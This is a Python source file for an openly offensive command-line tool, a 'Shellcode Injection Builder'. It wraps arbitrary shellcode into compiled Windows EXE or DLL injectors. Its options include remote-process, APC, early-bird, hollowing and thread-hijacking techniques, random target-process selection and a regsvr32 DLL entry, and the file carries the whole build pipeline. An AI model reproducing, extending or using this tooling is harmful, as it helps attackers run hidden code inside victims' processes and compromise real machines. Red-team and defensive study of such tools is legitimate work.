import argparse
import shutil
from injectgen import shellcode, builder, compiler


def parse_args():
    parser = argparse.ArgumentParser(description="Shellcode Injection Builder CLI")

    parser.add_argument(
        "--technique",
        required=True,
        choices=[
            "classic",
            "classic-remote",
            "apc",
            "early-bird",
            "hollowing",
            "thread-hijacking"
        ],
        help="Injection technique to use"
    )

    parser.add_argument(
        "--shellcode-file",
        required=True,
        help="Path to raw shellcode file (binary format)"
    )

    parser.add_argument(
        "--format",
        choices=["exe", "dll"],
        default="exe",
        help="Output format (default: exe)"
    )

    parser.add_argument(
        "--remote-pid",
        type=int,
        help="Remote process ID (required for remote techniques)"
    )
    
    parser.add_argument(
        "--random-pid",
        action="store_true",
        help="Pick a random remote process ID (remote techniques only)"
    )

    parser.add_argument(
        "--dll-entry",
        choices=["dllmain", "regsvr32"],
        help="DLL entry point behavior when building a DLL"
    )

    parser.add_argument(
        "--compiler",
        help="Compiler executable to invoke (auto-detects MinGW or g++)"
    )

    parser.add_argument(
        "--emit-source",
        help="Write the generated C++ source to this path"
    )

    parser.add_argument(
        "--static-runtime",
        dest="static_runtime",
        action="store_true",
        help="Link the standard library statically (fixes missing libstdc++ on Windows)"
    )

    parser.add_argument(
        "--no-static-runtime",
        dest="static_runtime",
        action="store_false",
        help="Keep the standard library dynamic (default for MSVC)"
    )
    parser.set_defaults(static_runtime=None)

    parser.add_argument(
        "--arch",
        choices=["x64", "x86"],
        default="x64",
        help="Target architecture for the generated binary"
    )

    parser.add_argument(
        "--output",
        default="injector.exe",
        help="Name of the output file"
    )

    args = parser.parse_args()

    # Validate
    remote_required = ["classic-remote", "apc", "early-bird", "hollowing", "thread-hijacking"]
    if args.random_pid and args.remote_pid:
        parser.error("--random-pid cannot be used together with --remote-pid")

    if args.random_pid and args.technique not in remote_required:
        parser.error("--random-pid can only be used with a remote injection technique")

    if args.technique in remote_required and not (args.remote_pid or args.random_pid):
        parser.error(
            f"One of --remote-pid or --random-pid is required for technique '{args.technique}'"
        )

    if args.dll_entry and args.format != "dll":
        parser.error("--dll-entry can only be used when --format dll")

    if args.format == "dll" and not args.dll_entry:
        args.dll_entry = "dllmain"
    elif args.format != "dll":
        args.dll_entry = None

    template_map = {
        "classic": "classic",
        "classic-remote": "classic"
    }

    try:
        args.template = template_map[args.technique]
    except KeyError:
        parser.error(f"Technique '{args.technique}' is not implemented yet")

    if not args.compiler:
        preferred = {
            "x64": ["x86_64-w64-mingw32-g++", "g++"],
            "x86": ["i686-w64-mingw32-g++", "g++"]
        }
        for candidate in preferred[args.arch]:
            if shutil.which(candidate):
                args.compiler = candidate
                break

    if not args.compiler:
        parser.error("Unable to locate a suitable C++ compiler. Specify one with --compiler.")

    if args.static_runtime is None:
        compiler_name = args.compiler.lower()
        args.static_runtime = "mingw" in compiler_name or compiler_name.endswith("g++")

    return args


def main():
    args = parse_args()

    # Step 1: Read + format shellcode
    shellcode_array = shellcode.load_shellcode(args.shellcode_file)

    # Step 2: Render template with variables
    rendered_code = builder.render_template(
        name=args.template,
        shellcode=shellcode_array,
        pid=args.remote_pid,
        random_pid=args.random_pid,
        build_type=args.format,
        dll_entry=args.dll_entry
    )

    if args.emit_source:
        with open(args.emit_source, "w") as f:
            f.write(rendered_code)
        print(f"[+] Wrote generated source to {args.emit_source}")

    # Step 3: Compile to .exe or .dll
    compiler.compile_cpp(
        source_code=rendered_code,
        output_path=args.output,
        format=args.format,
        compiler=args.compiler,
        arch=args.arch,
        static_runtime=args.static_runtime
    )

    print(f"[+] Built: {args.output}")


if __name__ == "__main__":
    main()
